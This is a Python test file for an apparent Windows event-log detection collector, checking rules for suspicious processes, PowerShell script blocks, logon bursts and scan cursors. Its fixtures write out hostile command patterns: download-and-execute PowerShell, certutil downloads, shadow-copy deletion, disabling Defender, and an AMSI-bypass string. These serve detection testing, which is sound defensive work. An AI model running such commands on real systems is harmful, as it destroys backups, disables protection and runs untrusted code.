import json
import os
import sys
import unittest
from datetime import datetime, timedelta, timezone
from xml.sax.saxutils import escape

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from arkham.alerts import AlertEngine  # noqa: E402
from arkham.collectors import event_log as ev  # noqa: E402

NOW = datetime(2027, 1, 1, 15, 0, tzinfo=timezone.utc)
STATE = {"cursors": {log: 0 for log in ev.LOGS}, "failures": []}
PS_EXE = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"


def event(event_id, record=1, seconds_ago=60, **data):
    when = (NOW - timedelta(seconds=seconds_ago)).strftime("%Y-%m-%dT%H:%M:%S")
    fields = "".join(f'<Data Name="{k}">{escape(v)}</Data>'
                     for k, v in data.items())
    return ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
            f'<System><EventID>{event_id}</EventID>'
            f'<TimeCreated SystemTime="{when}.1234567Z"/>'
            f'<EventRecordID>{record}</EventRecordID>'
            '<Security UserID="S-1-5-21-1-1001"/></System>'
            f'<EventData>{fields}</EventData></Event>')


def process(command="", image=PS_EXE, parent="C:\\explorer.exe", **kwargs):
    return event(4688, NewProcessName=image, ParentProcessName=parent,
                 CommandLine=command, SubjectUserName="eve",
                 SubjectDomainName="PC", SubjectUserSid="S-1-5-21-1-1001",
                 **kwargs)


def logon(event_id, record, seconds_ago, user="eve", ip="203.0.113.5"):
    return event(event_id, record, seconds_ago, TargetUserName=user,
                 TargetDomainName="PC", IpAddress=ip, LogonType="3")


def scan(security=(), powershell=(), sysmon=(), state=STATE):
    rows = {ev.SECURITY: security, ev.POWERSHELL: powershell, ev.SYSMON: sysmon}

    def run(command):
        log = next(name for name in rows if f"'{name}'" in command)
        value = rows[log]
        if isinstance(value, Exception):
            raise value
        return {"Newest": 100, "Last": len(value), "Events": list(value)}
    return ev.collect("device-001", state, run=run, now=NOW)


def rules(result):
    return [f["ruleId"] for f in result[0]]


class ProcessTests(unittest.TestCase):
    def test_suspicious_commands(self):
        cases = (
            (ev.ENCODED, process("powershell.exe -nop -enc " + "QUJD" * 10)),
            (ev.OFFICE_CHILD, process(parent="C:\\Office\\WINWORD.EXE")),
            (ev.DOWNLOAD, process("certutil -urlcache -f http://x.test/a a",
                                  "C:\\Windows\\System32\\certutil.exe")),
            (ev.BACKUP_DELETE, process("vssadmin delete shadows /all",
                                       "C:\\Windows\\System32\\vssadmin.exe")),
            (ev.DEFENDER_OFF, process(
                "powershell Set-MpPreference -DisableRealtimeMonitoring $true")),
        )
        for rule, row in cases:
            with self.subTest(rule=rule):
                self.assertEqual(rules(scan([row])), [rule])

    def test_ordinary_commands_are_quiet(self):
        for command in (
            "powershell.exe -ExecutionPolicy Bypass -File C:\\build\\script.ps1",
            "powershell.exe -ep Bypass -File C:\\averylongfoldername\\x.ps1",
            "powershell Set-MpPreference -DisableRealtimeMonitoring $false",
        ):
            with self.subTest(command=command):
                self.assertEqual(rules(scan([process(command)])), [])

    def test_sysmon_and_security_share_a_resource(self):
        command = "powershell.exe -enc " + "QUJD" * 10
        sysmon = event(1, Image=PS_EXE, ParentImage="C:\\explorer.exe",
                       CommandLine=command, User="PC\\eve")
        findings = scan([process(command)], sysmon=[sysmon])[0]
        self.assertEqual(len(findings), 2)
        self.assertEqual(len({f["resourceId"] for f in findings}), 1)

    def test_secrets_are_masked(self):
        row = process("cmd /c run --password hunter2 token=abc",
                      "C:\\cmd.exe", "C:\\EXCEL.EXE")
        text = json.dumps(scan([row])[0])
        self.assertNotIn("hunter2", text)
        self.assertNotIn("token=abc", text)


class ScriptTests(unittest.TestCase):
    def test_script_rules(self):
        cases = (
            (ev.AMSI_BYPASS, "$f = 'amsiInitFailed'"),
            (ev.DOWNLOAD_RUN, "iex (New-Object Net.WebClient).DownloadString('x')"),
            (ev.DOWNLOAD_RUN, "iwr https://x.test | iex"),
        )
        for rule, text in cases:
            with self.subTest(text=text):
                row = event(4104, ScriptBlockText=text)
                self.assertEqual(rules(scan(powershell=[row])), [rule])

    def test_plain_download_is_quiet(self):
        row = event(4104, ScriptBlockText="iwr https://x.test -OutFile a.zip")
        self.assertEqual(rules(scan(powershell=[row])), [])

    def test_own_commands_do_not_trigger_rules(self):
        for log in ev.LOGS:
            row = event(4104, ScriptBlockText=ev.read_command(log, 5))
            self.assertEqual(rules(scan(powershell=[row])), [])


class LogonTests(unittest.TestCase):
    def failures(self, count, start=1, **kwargs):
        return [logon(4625, start + i, 300 - i, **kwargs) for i in range(count)]

    def test_burst_threshold(self):
        self.assertEqual(rules(scan(self.failures(9))), [])
        self.assertEqual(rules(scan(self.failures(10))), [ev.LOGON_BURST])

    def test_success_after_burst(self):
        rows = self.failures(10) + [logon(4624, 20, 100)]
        self.assertEqual(rules(scan(rows)),
                         [ev.LOGON_BURST, ev.LOGON_AFTER_BURST])

    def test_other_user_or_address_signing_in_is_quiet(self):
        rows = self.failures(10) + [logon(4624, 20, 100, user="bob"),
                                    logon(4624, 21, 100, ip="203.0.113.9")]
        self.assertEqual(rules(scan(rows)), [ev.LOGON_BURST])

    def test_burst_across_two_scans(self):
        first = scan(self.failures(6))
        state = json.loads(json.dumps(first[2]))
        second = scan([logon(4625, 10 + i, 200 - i) for i in range(4)],
                      state=state)
        self.assertEqual(rules(first) + rules(second), [ev.LOGON_BURST])

    def test_slow_failures_are_quiet(self):
        rows = [logon(4625, i, 20000 - i * 120) for i in range(1, 15)]
        self.assertEqual(rules(scan(rows)), [])


class ScanTests(unittest.TestCase):
    def test_first_scan_only_sets_cursors(self):
        commands = []

        def run(command):
            commands.append(command)
            return {"Newest": 7, "Last": 0, "Events": []}
        _, _, state = ev.collect("device-001", run=run, now=NOW)
        self.assertEqual(set(state["cursors"].values()), {7})
        self.assertFalse(any("EventRecordID" in c for c in commands))

    def test_full_batch_continues_from_last_event(self):
        rows = [logon(4624, i, 60) for i in range(ev.MAX_EVENTS)]
        _, summary, state = scan(rows)
        self.assertEqual(state["cursors"][ev.SECURITY], ev.MAX_EVENTS)
        self.assertEqual(summary["moreWaiting"], [ev.SECURITY])

    def test_unreadable_log_keeps_its_cursor(self):
        denied = ev.CollectorError("denied")
        _, summary, state = scan(denied, sysmon=denied)
        self.assertEqual(state["cursors"][ev.SECURITY], 0)
        self.assertEqual(summary["status"], "partial")
        self.assertIn(ev.LOG_CLEARED, summary["errors"])
        self.assertIn(ev.DEFENDER_OFF, summary["completedRuleIds"])

    def test_missing_sysmon_is_not_an_error(self):
        summary = scan(sysmon=ev.CollectorError("not found"))[1]
        self.assertEqual(summary["status"], "success")

    def test_bad_event_is_counted_not_fatal(self):
        findings, summary, _ = scan(["<Event", event(1102)])
        self.assertEqual(summary["unreadableEvents"], 1)
        self.assertEqual(len(findings), 1)

    def test_alerts_and_replay(self):
        engine = AlertEngine()
        row = event(1102, seconds_ago=-3600)  # clock was set back
        findings, summary, _ = scan([row])
        ids = engine.process_scan(findings, summary)
        self.assertEqual(len(ids), 1)
        findings, summary, _ = scan([row])
        self.assertEqual(engine.process_scan(findings, summary), [])
        self.assertEqual(engine.alerts[ids[0]]["occurrences"], 1)


if __name__ == "__main__":
    unittest.main()
